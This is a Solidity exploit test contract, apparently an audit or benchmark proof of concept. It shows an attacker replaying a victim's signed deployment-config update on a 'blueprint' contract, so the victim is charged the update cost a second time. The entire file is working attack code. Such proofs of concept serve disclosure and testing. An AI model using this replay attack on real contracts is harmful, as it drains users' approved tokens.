// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L07_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant COST = 100e18;
    address victim;
    address attacker = address(0xBEEF);
    address worker = address(0xCAFE);

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndProve(bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 reqId)
    {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(pid, proposal, worker, url, address(mockToken));
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof1");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("project-1");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes32 reqId = _createAndProve(pid, proposal, url);

        string memory cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim legitimately submits the update: GeneratedProof -> Pickup, pays COST
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);

        // Worker re-submits proof -> GeneratedProof
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof2");

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the exact same signature
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);

        // Victim charged again on replay
        assertEq(beforeBal - mockToken.balanceOf(victim), COST, "replay did not charge victim");

        // Status was reset to Pickup: worker can submit proof again
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof3");
    }
}
